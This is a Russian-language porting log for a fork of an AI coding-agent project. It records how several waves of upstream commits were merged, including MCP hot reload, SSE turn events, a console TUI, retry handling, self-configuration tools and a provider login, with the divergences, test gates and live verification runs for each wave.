`procgroup_windows_test.go` — 9 тестов, включая `TestProcessGroupAliveFailsClosedWithoutAStartTime`
и `TestTerminateProcessGroupByPIDRefusesAPidTheRecordDoesNotDescribe`; `features/background_reap.feature`
+ `bdd_background_reap_test.go` (3 сценария, реальный второй пул поверх того же бандла);
`examples/httpserver/http_e2e_background_reap.py` (уже platform-aware у upstream — форковой правки
про POSIX-цикл не потребовалось).

### 4. ACP session-ready + `currentModeId` (upstream `2e0e915`, не-MCP половина)

`available_commands_update` уходил **до** ответа на `session/new`, то есть клиент получал команды
для сессии, идентификатор которой ещё не знал. Добавлен интерфейс `sessionReadyHandler` и
`Manager.HandleSessionReady`; вызовы `sendAvailableSlashCommands` убраны из `HandleSessionNew` и
`loadSessionFromDisk`. Плюс проводной фикс `ModeUpdate.ModeID` → `CurrentModeID` /
`json:"currentModeId"` (три вызова; `SessionSetModeParams.ModeID` — другая структура, не тронута;
`bridge.go` `ModeUpdate` не маппит, SPA не затронута — меняется формат для ACP-клиентов).

**Расхождения:** третий вызов `sendAvailableSlashCommands` — `cwd.go:98` в `SetSessionWorkspace` —
**оставлен на месте**: смена рабочей папки не отвечает ни на какой запрос. Хунки, которые в форке
уже были (`TryLock` в `acquireStubTurnLock`, введение `replaceConfiguredMCPClients`, смена сигнатуры
`connectMCPServer`), пропущены.

### 5. `deferPublish` (upstream `22a983b`) — единственное место, где «1:1» физически неприменимо

Реплей транскрипта паркуется в `state.pendingReadyNotify` и публикуется из `HandleSessionReady`.

**Вынужденная форковая правка.** У форка есть слой `internal/session/manager_load_flight.go`,
которого у upstream нет: через него HTTP-маршруты гонят `HandleSessionNew`/`HandleSessionLoad`, и
там `HandleSessionReady` не выстрелит никогда — дословный порт оставил бы навсегда припаркованное
замыкание с целым транскриптом. Поэтому `loadOrCreateSession` **сама** зовёт `m.HandleSessionReady(id)`
в обеих ветках. Это же сохраняет доставку `available_commands_update` для HTTP-созданных сессий
после переезда слэш-команд из блока 4. Подстраховка: `State.CloseAll` дренирует и выбрасывает
припаркованное замыкание.

Гард `m.server != nil` **не использован**: в форке HTTP-сервер тоже передаёт непустой sender
(`external/httpserver/commands.go`), так что этот признак ничего не различает — защищает именно дренаж.

**Тест (форковый):** `TestHTTPLoadPublishesTheReplayInsteadOfParkingIt` + тест-шов
`export_ready_notify_test.go`. **Проверено «наоборот»:** без дренажа тест падает на «0 available-commands
updates».

### 6. Живая перезагрузка MCP (upstream `2e0e915` MCP-половина + `8ffa6ca` + `3503593`)

Синхронно, как у upstream. `ReplaceConfig` сравнивает только `MCPServers` и при изменении зовёт
`reloadConfiguredMCPServers(ctx)` с бюджетом `mcpReloadTimeout = 30s`. Сессия с идущим ходом не
трогается: флаг `mcpReloadPending` ставится **до** пробы блокировки, а свап делается, когда ход
отпустит замок (`drainPendingMCPReload`). Дозвон, который не уложился в ctx, **выбрасывается**
(`applyConfiguredMCPReload`), а не устанавливается: пустой результат ничего не говорит о конфигурации
оператора и снял бы у здоровой сессии её инструменты.

**Расхождения:**
- Дозвон идёт через **форковый `m.configuredMCPClients(ctx, cwd)`** — параллельный и с
  `mcp.NewTrustGate` внутри, так что гейт доверия остаётся на единственной двери, а перезагрузка
  является **свежей оценкой доверия**, а не повтором того, с чем сессия стартовала.
- **Оборачиваются три acquirer'а, а не два.** Кроме `AcquireComposerTurnLock` и
  `HandleSessionPromptWithSender` есть форковый **`AcquireComposerTurnLockWaiting`** — именно им
  пользуется стримящий композер SPA (потом передаёт ход с `SkipTurnLock`), поэтому без обёртки
  основной HTTP-путь не дренировал бы **никогда**.
- `SetSessionWorkspace` намеренно берёт сырой замок: она только что сама передозвонилась под новый
  cwd, дренаж повторил бы ту же работу.
- Из `e43f3ea` понадобился **один хунк** — guard `mcpClosed` в `addMCPClient`.
  `replaceConfiguredMCPClients` и `CloseAll`→`markMCPClosed` у форка уже были (записано, чтобы
  следующая волна не искала).
- `manager_mcp_reload_test.go`: в хелпер добавлено ожидание `WaitMCPReady` — форк дозванивается
  на фоне, у upstream дозвон инлайновый, поэтому клиентов после `HandleSessionNew` ещё нет.
  По той же причине из `bdd_acp_session_test.go` удалён дубликат `assertMCPClientNames`:
  форковый в `manager_test.go` строго сильнее (ждёт гейт готовности).

**Тесты:** `features/acp_session_integration.feature` (4 сценария, все зелёные),
`internal/session/manager_mcp_reload_test.go`, `external/httpserver/mcp_config_http_test.go`, плюс
**форковый** `TestReplaceConfigDrainsThroughTheWaitingComposerLock` — acquirer, которого у upstream
нет. **Проверено «наоборот»** трижды: без выброса ctx-просроченного дозвона падает
`TestReloadKeepsClientsWhenContextExpired`; без дренажа на релизе замка падает
`TestReplaceConfigDefersMCPReloadWhileTurnHoldsLock`; без обёртки на `AcquireComposerTurnLockWaiting`
падает форковый тест.

### 7. ConfirmDialog (upstream `814701f` + `bb90e09` + `df305ba`, одним коммитом)

`814701f` в одиночку не собирается (удаляет `sessionDeleteBackdropSuppress`, не разведя `App.tsx`),
`df305ba` удаляет два CSS-правила из `bb90e09` — взята итоговая форма каждого файла. Нативный
`confirm()` заменён React-диалогом в трёх местах: удаление черновика, удаление чата
(`App.tsx`), удаление задания планировщика (`SchedulerJobEditorSheet.tsx`).
`sessionDeleteBackdropSuppress.{ts,test.ts}` удалены — их подпорка больше не нужна.

**Расхождения:**
- **i18n (upstream — целиком английский).** Три английских дефолта (`"Cancel"`, `"Confirm"`,
  `"Confirm action"`) не видны линту `noHardcodedStrings` (это JS-дефолты, а не JSX-текст), но
  уехали бы в прод непереведёнными — заменены на `confirm.cancel` / `confirm.confirm` /
  `confirm.ariaLabel` через не-хуковый `translate` (конвенция форка для дефолтов). Плюс новые
  `app.confirmDeleteDraftBody`, `app.confirmDeleteChatBody`, `app.delete`,
  `scheduler.confirmDeleteBody`; существующие `app.confirmDelete*` переформулированы в вопрос.
  Все ключи — и в `en.ts`, и в `ru.ts` (гейт `messagesParity`).
- **`ConfirmProvider` смонтирован внутри `I18nProvider`** (у форка дерево
  `StrictMode → AppErrorBoundary → I18nProvider → App`, хунк upstream ждёт `App` прямо под
  `StrictMode`), чтобы подписи резолвились в активной локали, а падение диалога ловил
  `AppErrorBoundary`.
- **`df305ba` для форка обязателен, а не косметика:** у форка есть свой window-listener на Escape
  (`App.tsx`), закрывающий планировщик и шторку сессий; без capture-фазы и `stopImmediatePropagation`
  отмена подтверждения схлопывала бы ещё и шторку.
- **CSS:** ~162 строки вставлены перед `.workspace-menu`; `--coddy-*` → `--foxxycode-*`
  (в форке 0 вхождений `--coddy-`, а `postcss-resolve-color-mix.mjs` жёстко валит сборку на
  нерезолвящейся custom property). Запрещённых Chromium-104 конструкций нет; `check:compat` зелёный.

**Гейты:** 974 vitest-теста (165 файлов), `build` + `check:compat` + `build:go` (ассеты `go:embed`
пересобраны), `go test -tags=http,ui ./external/httpserver`.

### 8. Хуки правил OpenCode и ZCode (upstream `03aacf1` + `122d50d`)

Обоих каталогов в форке не было (только `.codex/`). Портированы как есть:
`.opencode/{package.json,lib,plugins,tests}`, `.zcode/{config.json,hooks/attach_rules.py}`,
`docs/opencode-hooks.md`, `docs/zcode-hooks.md`, `.gitignore` (+`.zcode/plans/`, `.zcode/sessions/`),
`README.md`, секция `AGENTS.md` переименована в **Codex, OpenCode, Cursor and ZCode rules**.
Ребренд: `zcode-coddy-rules` → `zcode-foxxycode-rules`, temp-префикс в тесте плагина.
В `.zcode/config.json` сохранён `python` (а не `python3`) — комментарий про Windows Store stub
здесь по делу.

**`Makefile` — ручной мерж:** форковый `.PHONY` несёт 12 лишних целей; добавлены
`test-opencode-rules`, `check-windows`, `lint-windows`; `test:` получил префикс
`test-opencode-rules`. Хунк `install:` не применялся — форк переписал его на многострочный блок.

**Проверено:** `node --test .opencode/tests/project-rules.test.js` — 8/8; ZCode-хук прогнан руками
обоими событиями на этом репозитории (`SessionStart` отдаёт 3 always-правила, 5727 байт;
`PreToolUse` на `external/httpserver/server.go` подтягивает `api-layer.mdc`, 5850 байт).

### 9. Windows-CI, правило про скриншот, ассеты (upstream `f409c52` + `859b484` + `990c429`)

- `.github/workflows/tests-on-pr.yaml`: задания `cross-build-windows` (ubuntu, `make check-windows`)
  и `test-windows` (`windows-latest`, `internal/platform` + `internal/bgtask` + `internal/tools/shell`),
  плюс второй шаг golangci-lint с `GOOS: windows`. Проверено, что эти три пакета **не** шеллятся
  в `rg` (упоминания `rg` там — только строковый валидатор Ask-режима), поэтому ripgrep на
  windows-раннере не нужен.
- `Makefile`: цели `check-windows` (кросс-сборка + `go vet` по всем не-`ui` комбинациям тегов,
  включая тестовые файлы) и `lint-windows`.
- `.claude/rules/testing.md` + зеркало `.cursor/rules/testing.mdc` — по пункту про Windows-гейты.
- `859b484` **переписан, а не cherry-pick'нут**: форковый `.claude/rules/workflow.md` разошёлся
  (свои пункты **Rules sync** и **Changelog**, удалённая секция BDD upstream). Новый шаг 5
  (скриншот каждой изменённой UI-поверхности в PR) вставлен, шаги 5-8 → 6-9, `paths:` += `external/ui/**/*`.
  Зеркало `.cursor/rules/workflow.mdc` перегенерировано из `.md`, **форковый `alwaysApply: false`
  сохранён**. Обновлены `.codex/rules.md` и `AGENTS.md`.
- `990c429`: взяты **только** 10 PNG `docs/assets/pw-confirm-*.png` (первый `git checkout` тянул
  весь upstream'ский `docs/assets/` с coddy-брендированными логотипами и затирал форковый
  `INDEX.md` — откачено). В `INDEX.md` добавлена секция с явной пометкой, что кадры сняты с
  английского UI upstream.

### Осознанно принятые риски этой волны

- **Синхронный reload держит HTTP-запрос.** `ReplaceConfig` дозванивается прямо в запросе, а форк
  зовёт её из **двух** сохраняющих путей (`config_http.go`, `skills_mgmt.go`), поэтому сохранение
  настроек может занять до 30 с × число живых сессий. У upstream та же цена, но вызывающий один.
- **Три писателя `configuredMCPClients` не упорядочены между собой.** Старт сессии и
  `SetSessionWorkspace` публикуют из фоновой горутины, reload — синхронно; медленный стартовый
  дозвон может лечь поверх более свежего reload. У upstream писателей два и оба синхронные.
  Чинится монотонной эпохой публикации — отдельным PR.

### Живой прогон (реальный провайдер `neuraldeep`)

Бинарь `-tags "http ui"`, изолированные `FOXXYCODE_HOME`/`FOXXYCODE_CONFIG`/cwd во временном
каталоге вне репозитория, ключ **только** через `${NEURALDEEP_API_KEY}` в конфиге (на диск не
попадает). Модель `nd/gpt-oss-120b`. Тела запросов идут из файла через Python — кириллицу в
аргументе `curl`/PowerShell ломает слой запуска процесса, а не продукт.

- **Ретраи.** `llm_retry_max: 1` против всегда-500 эндпоинта: **ровно 2** запроса вверх — и для
  прямой YAML-модели, и для agent-хода. (Промежуточная ошибка стенда поймала и подтвердила
  дефолт: с несуществующим ключом `retry_max` применяется `llm_retry_max: 3` → 4 запроса,
  то есть скрытых SDK-ретраев нет ни в одной комбинации.)
- **Короткое cp1251-вложение** — тот самый баг блока 2. Файл `short.go`, **44 байта**, не валидный
  UTF-8, единственная кириллица — комментарий `// Готово`: модель процитировала его дословно.
  `note.txt` (43 байта): `«кавычки»`, `тире —`, `№ 5`, `ёж и Ёлка` — всё дошло целым.
- **Round-trip cp1251.** Модель через `edit` заменила строку на `итог — № 42, ёж`: файл на диске
  **остался cp1251** (не валидный UTF-8), правка применена, соседние строки целы.
- **Идентичность фоновых задач.** `process_started_at` пишется в `meta.json` и **совпадает с
  creation time от Windows до микросекунды** (`08:22:36.713972` в записи против `08:22:36.7139720`
  у ОС). Бинарь убит без drain — дерево пережило смерть процесса; после рестарта
  `background_list` в **той же сессии** отдаёт `bg_1 [orphaned] … still alive from an earlier run
  (pid 60356), reap with background_reap`; `background_reap` снёс его (процесса больше нет);
  повторный `reap` — «No leftover background processes from an earlier run».
- **Старый бандл без идентичности** (одноразовое изменение поведения): у записи вручную удалён
  `process_started_at` — задача **не показана** в `background_list`, **не тронута** `background_reap`,
  процесс остался жить. Ровно то, что описано в `docs/background-tasks.md` (**Upgrading**),
  то есть поведение задокументировано, а не сломано молча.
- **Hot-reload MCP.** Сессия открыта без configured-серверов → `PUT /foxxycode/config` с новым
  stdio-сервером (200) → `GET /foxxycode/mcp` показывает `settings-probe: connected, 1 tool` →
  **уже открытая** сессия вызвала его инструмент и получила `pong from settings-probe`.
  Удаление сервера тем же путём тоже применилось.
- **ConfirmDialog.** Удаление чата: `role="dialog"`, `aria-modal="true"`, portal в `body`,
  заголовок «Удалить чат?», тело «Чат и всё его содержимое будут удалены навсегда.», кнопки
  «Отмена» / «Удалить», фокус по открытию — на **Отмене**. **Escape отменяет диалог и оставляет
  шторку сессий открытой** (16 строк до и после) — это форковый фикс `df305ba`, без capture-фазы
  схлопнулась бы и шторка. Подтверждение реально удаляет (16 → 15 строк, `DELETE … → 200`).
  Консоль чистая; единственная 404 — `/foxxycode/scheduler/jobs`, потому что стенд собран без
  тега `scheduler`.

**Не покрыто живьём:** скриншоты SPA — панель браузера в этой среде не композитит кадры
(`screenshot` отваливается по таймауту), проверка сделана через DOM; и порядок ACP `session/new`
— ACP-транспорт не поднимался, поведение закрыто `features/acp_session_integration.feature`.

### Осталось нерешённым (перенесено)

- Четыре незакрытых «известных риска» волны `96c04fb → 6d46afe`.
- Четыре PNG `docs/assets/screenshot-tool-previews*.png` — тянутся с волны `6666606 → 19754e8`.
- Скриншоты ConfirmDialog со **своего** UI (по новому правилу из блока 9) — нужна среда с рабочей
  панелью браузера.

### Гейты этой волны (все зелёные)

`go build` (default и `http ui scheduler memory`); `go test ./cmd/... ./internal/...`;
`-tags=memory`, `-tags=scheduler`, `-tags=http`, `-tags=http,ui`, `-tags=http,scheduler,memory`
по `external/httpserver`; `go test ./internal/session/... -race`;
`GOOS=linux`/`GOOS=darwin`/`GOOS=windows go vet` (доказывает, что `procgroup_other.go` и обе
half'ы компилируются); `golangci-lint run` — **0 issues**; `node --test` — 8/8;
`npm run test` — **974 теста / 165 файлов**, `build` + `check:compat` + `build:go`.
`make test` целиком **не гонялся** — его шаг `ui-build` на этой машине падает, а `kilocode-main/`
ломает `./...`, поэтому сборка и линт идут по каталогам (`./cmd/... ./internal/... ./external/...`).

---

## Волна `fa7ecf1 → 12897ba` (теги `0.9.61`–`0.9.67`) — ГОТОВО

37 не-merge коммитов (2026-08-09…15), 282 файла. Волна делится ровно по авторам:
16 коммитов `hijera` — UI и HTTP, работа владельца форка, **отданная в апстрим**
(часть их содержимого здесь уже была); 21 коммит `Pavel Rykov` — консоль-TUI,
remote-клиент и фикс `question`-тула. Портирована пятью коммитами.

### Коммит 1 — переключатель языка в «Внешний вид» (`ba654e9`, `7594dae`, `9a79dc5`, `486a668`)

Сегментированный контрол из трёх кнопок во вкладке «Общие» заменён нативным
`<select>` во вкладке «Внешний вид», под сеткой тем (`AppearanceLanguagePicker`).
Портирован реестр `i18n/locales.ts`: список локалей перестал дублироваться в
`dictFor`, cookie-валидации, разборе `?lang=`, чтении конфига и опциях пикера.

**Расхождения (осознанные):** апстримовский пикер персистит только в cookie — наш
сохраняет `ui.locale` в конфиге, потому что этот ключ читают плагины IntelliJ и
VS Code; `AppearanceThemePicker` поэтому принимает `doc`/`setDoc`. Вкладка «Общие»
остаётся (режим отправки, статус-строка). Побочно починено: «Авто» теперь чистит
cookie `foxxycode_ui_lang` — раньше после переключения на «Авто» язык оставался
прежним до следующего явного выбора. Правило `.claude/rules/ui-spa.md`, запрещавшее
язык в Appearance, переписано вместе с зеркалом в `.cursor/rules`.

### Коммит 2 — мелкие фиксы (`2f177f4`, `637ff6b`, `1ee4a48`)

`question`-тул принимает формы аргумента, которые реально порождают модели (массив,
одиночный объект, любая из них внутри JSON-строки) — чистый cherry-pick, файл
побайтово совпадал с апстримовским. `detectReasoningLevels` узнаёт `gpt-oss*` и
`qwen3*`; для qwen3 запрос дополнительно несёт `chat_template_kwargs`
`{"enable_thinking": true}` — у Qwen это переключатель chat-шаблона, а не уровень
усилия. Удалены осиротевшие `messages/DiffView.tsx` и `chat/toolCallArgsDisplay.ts`
с их CSS.

### Коммит 3 — turn-события, реле и `GET /foxxycode/events` (`d1ff9b9`, `d7fe7df`, `6ecd99a`, `9a6bd7c`, `6afe3b3`)

Ход принадлежит сессии, а не запросу, который его начал: реле открывается на
**каждый** профильный ход, включая `stream:false`. `activeTurns` из множества стал
счётчиком с идемпотентным release — это чинит живой баг форка (`RunPlan` отмечает
сессию дважды, и внутренний возврат гасил активность). `turn_events.go` публикует
только фронты 0→1 и 1→0 на горутине хода; один наблюдатель покрывает HTTP, ACP,
gateway и background-waker. Новый SSE-роут `GET /foxxycode/events` (снимок активных
ходов → `event: ready` → живые фронты) принимает `?access_token=`. `Sender.stream`
разделён на `emit` + `interactive`, writer расширен до `io.Writer` (форковый шим
`relaySSEWriter` за ненадобностью удалён). Кадры реле стали целыми и нумерованными:
подрезка больше не рвёт кадр пополам, отставший подписчик помечается `desynced`,
`Last-Event-ID` возобновляет с нужного места, префикс `id:` — только на подписчицком
пути. `SkipTurnLock` расщеплён: отвязку хода от запроса взял `DetachFromRequest`.

**Расхождения:** сохранены `AcquireComposerTurnLockWaiting` и конверт `session_busy`;
`SendError` оставлен с аргументом-`error` и JSON-маршалингом (байты те же); ход
пробуждения фоновой задачи остаётся `interactive` — за его реле смотрит браузер,
который может ответить на запрос прав; абзац про возобновление, который апстрим
вклеил ещё и в описания POST-роутов `/permission`, `/question`, `/cancel`, к ним
не добавлен: это не подписчицкие потоки.

### Коммит 4 — SPA: события ходов, возобновление реле, вложения-картинки (`8d3dfa8`, `8a278a0`, `45f8069`, `e170a3d`)

Именованные `event: error` больше не проваливаются мимо всех веток ридера (раньше
цикл крутился до закрытия сокета и оставлял пустой пузырь ассистента). `sse.ts`
разбирает `id:`, ре-аттач шлёт `Last-Event-ID`, `event: desync` перечитывает
транскрипт. `chat/serverEvents.ts` подписан на `/foxxycode/events` (на `fetch`, не
`EventSource`: нужен `Authorization` от env-шима), и пока подписка жива, 2-секундный
поллинг сужается до локальных композеров. Картинка из буфера обмена прикрепляется
вставкой (`pasted-<n>.<ext>`), вложение само по себе — валидное сообщение, чипы для
немультимодальной модели показываются перечёркнутыми и не уходят на сервер.
Бэкенд пишет ограниченную PNG-миниатюру рядом с ассетом и отдаёт её из
`GET /foxxycode/sessions/{id}/assets/{name}/thumbnail`; пузырь показывает blob-превью
сразу и меняет его на серверный URL, освобождая blob.

**Расхождения:** апстримовский `composerStreamError.ts` дублирует форковый
`liveTurnRecovery.ts` — код `no_active_stream` добавлен в существующий модуль;
обработчик `turn_started` переиспользует форковый `reconnectLiveStreamIfActive`;
**drop по-прежнему вставляет `@path`-упоминание**, а не прикрепляет файл — это
форковый контракт IDE-drag-drop, а вставка закрывает случай с картинкой.

### Коммит 5 — консоль-TUI и remote-клиент (`4e7dbb6` + follow-up, `6421537`, `eabb614`)

`external/cli` (+`tui`) за тегом `cli` — TUI написан руками, без bubbletea; блок
аддитивный, `internal/agent`/`internal/session`/`internal/acp`/`external/httpserver`
ради него не менялись. `internal/remote` — ACP-фасад над HTTP, так что
`foxxycode acp --remote` и `--remote` у консоли работают против сервера на другой
машине. Голый `foxxycode` в терминале открывает консоль; аргумент с ведущим `-`
уходит туда же (`-c`, `-p`). Desktop-сборка сохраняет свой слот: она линкуется с
`-H=windowsgui` и tty-пробу не проходит.

**Расхождения:** режимы стали data-driven (апстрим хардкодит `agent`+`plan` в трёх
местах; консоль строит список из ACP `ModeState`, remote-хендлер — из профильных
строк `GET /v1/models`); добавлены `Manager.ToolCallResult`, роут
`GET /foxxycode/commands` и поле `mode` в `GET .../messages`; метки времени сессий
переведены на `RFC3339Nano` — посекундной точности не хватало для устойчивого
порядка «новейшая первой»; `docs/assets/cli-tui/*` (coddy-брендинг) и сторонний
`pi-tui-reference` намеренно не импортированы.

### Гейты

`go test` по умолчанию, с `-tags cli`, `-tags http`, `-tags http,cli`;
`golangci-lint` в обоих проходах (без тегов и с `cli`); `GOOS=windows` build и vet
с `cli`; 1001 vitest; `build:go` + `check:compat`.

### Живой прогон

На реальном бинаре `-tags "http ui"` с изолированным home: селект языка под темами
на 1280px и 390px, без горизонтального переполнения, границы и поле резолвятся по
теме в light и dark; выбор пишет `ui.locale` в `config.yaml` и меняет надписи без
перезагрузки, «Авто» пишет пустую строку и чистит cookie, во вкладке «Общие» языка
нет; `GET /foxxycode/events` отдаёт `retry` + `event: ready`, затем `turn_started` и
`turn_ended` для хода, начатого отдельным `stream:false` POST-ом; загруженная
картинка попадает в `assets/`, транскрипт отдаёт `files[]` с `preview_url`, и по
нему приходит настоящий PNG с immutable-заголовками; у консоли `-h` перечисляет
новые входы, `-p` доходит до агента, голый запуск через пайп печатает usage,
а lean-сборка отвечает подсказкой про пересборку.

**Отложено:** скриншоты изменённых SPA-поверхностей — панель браузера в этой среде
не композитит кадры, поэтому проверка велась через DOM и вычисленные стили.

---

## Волна `12897ba → 1a84b37` (теги `0.9.68`–`0.9.79`) — ГОТОВО

42 не-merge коммита (2026-08-02…24), 212 файлов, ~16k строк. Портирована десятью
коммитами на ветке `claude/port-coddy-agent-changes-ad8251`. Разведка перед портом
показала, что слой `internal/llm` разошёлся слабо и **ортогонально** (картинки,
retry-логгер, `Compacted`, `MaxContextTokens`), `external/cli` практически совпадает
с upstream, а enhance-prompt в форке **первичен** — upstream получил его от нас.

### 1. llama.cpp SSE (`3a1e654` + 3 review-раунда, наш `01220c3`)

SSE-сканер вынесен из `openai.go` в `openai_stream.go` и принимает то, что реально
шлёт llama.cpp: keep-alive-комментарии, пустые data-кадры и нестандартное поле
`error:`. Сообщение сервера («the request exceeds the available context size»)
доходит до оператора вместо «unexpected end of JSON input». Битые кадры отбиваются
строго; типизированная ошибка стрима — источник истины в `httpStatusFromError`
(без падения в подстрочный матчер), и после уже отданных дельт ретрая нет вовсе.

### 2. `models[].stream: false` (`adb4a4a`…`a9b92bf`, наш `20bfce8`)

`blockingProvider` внутри resilient-обёртки: один `Complete` и переигрывание
готового ответа через тот же chunk-колбэк. Ключ трёхзначный (`*bool`), поэтому
форма настроек рисует незаданный тумблер из schema-дефолта, а не из
`Boolean(undefined)`; для `codex` комбинация отбивается. ReAct несёт `llmTransport`
и снимает два гарда, которые для блокирующего ответа бессмысленны: таймер первого
токена и часы reasoning (иначе в транскрипт попадала выдуманная длительность).
SSE-ответ шлёт keepalive-комментарий после 15 с тишины, привязанный к своей
stop-функции, а не к контексту запроса.

**Расхождения:** гард первого токена остаётся на форковых 30 с (upstream — 90 с);
прямой YAML-путь — форковый `server_direct.go`; новая строка схемы переведена.

### 3. Retry-After и обрыв стрима (`4cf9c39`, наш `1eb2c60`)

Пауза берётся у сервера (`Retry-After-Ms` / `Retry-After`, затем фразы
«Limit resets at» и «retry in Ns»), потолок 60 с; `llm_min_interval_ms` переехал
внутрь цикла ретраев. Обрыв на середине больше не выдаётся за законченный ответ:
оба диалекта отдают типизированный `streamTruncatedError`, сохраняют увиденный
текст и выбрасывают недостроенные тулколы. Транспортные сбои без статуса
(reset, unexpected EOF, http2) стали retryable — но только пока ничего не отдано
вызывающему. Новые ключи: `agent.llm_first_token_timeout_ms`,
`providers[].timeout_ms`; `agent.llm_retry_max` стал `*int` (явный 0 выключает ретраи).

**Расхождения:** дефолт таймаута — форковые 30 с; `resilient.go` сохраняет форковый
warn-лог и классификацию `net.Error.Timeout()`; jsondto/schema_ui_defaults идут по
форковой конвенции прямого копирования указателей.

### 4. Самонастройка: uci-стейджинг (`f935091`, `7ae890b`, `c82c711`, `cbc171a`, наш `e9f0a30`)

Семейство `config_get / config_set / config_changes / config_commit / config_revert /
config_rollback`: команды стейджатся и валидируются по схеме, файл трогает только
подтверждённый commit, после которого `Manager.ReloadConfigForSession` пересобирает
скиллы, правила, MCP-клиентов и реестр тулов, а ReAct обновляет определения и права
на границе между двумя вызовами модели — настройка действует внутри того же хода.
Bundled-скилл `configure-foxxycode` учит модель синтаксису и порядку «подтвердить →
закоммитить».

**Расхождения:** reload **заново прогоняет MCP-гейт доверия** против применяемой
конфигурации (иначе перезагрузка стала бы обходом доверия к `.foxxycode/mcp.json`),
а заблокированный сервер возвращается предупреждением с командой одобрения;
тулы разложены по **четырём** форковым режимам, а не двум (`plan` получает
`config_get` + `config_changes`, `docs`/`ask` — ничего); состояние сессии использует
форковую пару `replaceConfiguredMCPClients`/`addMCPClient`; два commit-теста,
ломающие запись снятием бита с каталога, пропускаются на Windows.

### 5. Кнопка улучшения промпта в context-row (`7a30b6d`, `ff00511`, `094e0b7`, наш `eaf9c0f`)

Кнопка уехала из нижней панели в новый `.composer-context-row` (24×24, прижата
вправо; ниже 520px — в правый верхний угол строки). Заодно `.composer-context-chips`
стал `display: contents`, поэтому длинная ветка переносит только те чипы, что реально
не помещаются, а не всю группу.

**Расхождения:** строка рендерится всегда (форковый `WorkspaceChips` умеет вернуть
`null`); подпись остаётся локализованной. Проверено в браузере на собранном бинаре.

### 6. Идентичность в системном промпте (`dac54cd`, `0931c01`, `04f2ff6`, наш `99c14e1`)

`internal/prompts/identity.go`: `WithIdentity` гарантирует, что имя продукта попадает
в те 220 символов, которые читает шлюз. Применено к промпту хода, обоим движкам
компакции, заголовкам сессий, describe, enhance и memory-копайлоту.

**Расхождение:** форк открывает промпт директивой `## Response language`, которая для
части локалей сама по себе выталкивает начало шаблона за окно, поэтому `WithIdentity`
оборачивает директиву вместе с шаблоном и даёт единственную строку идентичности —
встроенные шаблоны намеренно **не** брендируются (иначе строка печаталась бы дважды).
Upstream-тест, требующий обратного, переписан под форковую схему.

### 7. Консоль: `!!` — локальная команда мимо агента (`f149b67`, `1fb0a2f`, `e0b69d9`, наш `e4ed152`)

`internal/tools/shell/operator.go` переиспользует обработку процессов `run_command`
(тот же шелл, отсоединённая группа, декодирование и санитайз) и намеренно ничего
больше: без permission-гейта (принципал — оператор), без сессии, без пула, без
persisted-тулкола; хранится хвост в 256 КиБ. В консоли — зелёная рамка редактора,
свой блок транскрипта, `escape` как убийца и жёсткое «одна за раз».

Попутно: `TerminateProcessGroup` на Windows читает код возврата `taskkill` вместо
предположения об успехе и больше не убивает сам `taskkill` по дедлайну; редактор не
обрезает полусимвол, пока может прийти продолжение.

### 8. Вход в хаб NeuralDeep (`9fb7c5f`, `d2a8b16`, наш `7da2a60`)

`foxxycode providers login|list|logout` плюс те же роуты по HTTP и блок входа в
настройках. Ключ живёт на сервере (`providers/<name>/neuraldeep-auth.json`) и не
попадает в `config.yaml`; порядок учётных данных — явный ключ, команда, env, затем
сохранённый вход.

**Расхождения:** переменная окружения `FOXXYCODE_NEURALDEEP_BASE_URL`, managed-source
`foxxycode`, контракт хаба не тронут; пути учётных данных унифицированы через новый
`config.ProviderAuthPath`; ключи SPA следуют форковой схеме `settings.*` и переведены;
из upstream-набора тестов настроек взяты только три NeuralDeep-теста; проба моделей
принимает neuraldeep-запрос со своим ключом без имени провайдера (на это опирается
форковый онбординг).

### 9. SPA/HTTP: ветки и крупные тулколы (`ce45fae`, `97eb137`, `f117beb`, `db0c589`, `afd13dc`, `f4747fd`, `c0d7a1e`, наш `62bfe82`)

Удаление сессии вычёркивает её из `branches.json` родителя, ветка с одной нитью
схлопывается, а чтение лечит устаревший файл. Карточки `write`/`edit`/`apply_patch`
получили ограниченное окно и переключатель «Ещё…»/«Свернуть», восстановленная сессия
дотягивает полные аргументы, а `chat/toolCallArgs.ts` не даёт reconcile подменить
полные аргументы усечённым превью.

**Форковый баг, вскрытый портом:** базовое правило `.permission-preview-viewport`
потеряло `max-height`/`overflow` ещё при порте волны превью — ничего не клипалось и
переключатель не мог появиться в принципе. Восстановлено.

### 10. Хвост волны (наш `84d6ccd`)

Записи конфигурации сериализованы с транзакцией `config_commit`: редакторы MCP-серверов,
политики доверия и источников скиллов делают полный read-modify-write под общим файловым
локом и поверх **свежего** файла. Плюс спеки для `!!`, тест на место кнопки enhance и
документация (self-config в mcp-integration/skills/rules, NeuralDeep и композер в
`docs/ui.md` и `DESIGN.md`, e2e-скрипты в `examples/README.md`, список команд в `AGENTS.md`).

### Не портировано намеренно

- `docs/plans/cli-tui.md` — форк его сознательно не держит.
- Скриншоты `docs/assets/*` — по правилу форка кадры снимаются своим UI.
- Ребренд `internal/prompts/{agent,plan}.md` — см. расхождение в блоке идентичности.
- Upstream-овские `enhance_prompt_test.go` и remote-сценарий enhance — enhance родом из
  форка, у него своё (более широкое) покрытие, а в форковом remote-харнессе нет
  stub-провайдера.

### Живой прогон (реальный провайдер `neuraldeep`)

Бинарь `-tags "http ui cli"`, изолированные `home`/`config` вне репозитория, ключ только
через `NEURALDEEP_API_KEY` в окружении команды. Модели `neuraldeep/gpt-oss-120b` (поток)
и `neuraldeep/qwen3.6-35b-a3b-noreason` (`stream: false`).

- **Обычный ход** на потоковой модели: `-p` отдаёт ровно запрошенный ответ.
- **Идентичность**: на вопрос «что ты за продукт» модель отвечает «FoxxyCode AI coding
  assistant agent» — строка идентичности реально доезжает до модели.
- **`stream: false`**: ход на блокирующей модели проходит и отдаёт ответ целиком;
  гард первого токена и часы reasoning для него не взводятся.
- **`foxxycode providers list`**: показывает провайдера и источник учётных данных
  (без ключа в окружении — «no credentials» с подсказкой `providers login`).
- **HTTP-поверхность** (собранный бинарь, SPA из свежего бандла):
  `GET /foxxycode/providers/neuraldeep/neuraldeep-auth` → `200 {connected:false, source:"none"}`;
  в OpenAPI присутствуют все три пути `neuraldeep-auth`, путь `/foxxycode/sessions/{id}/branches`,
  операции `delete` + `patch` на `/foxxycode/sessions/{id}` и схема `NeuralDeepAuthStatus`;
  `/v1/models` отдаёт обе YAML-модели.
- **SPA**: кнопка улучшения промпта — элемент 24×24 в `.composer-context-row`,
  `.composer-context-chips` вычисляется как `display: contents`, базовое правило
  `.permission-preview-viewport` снова даёт `max-height: 190px` + `overflow: hidden`.
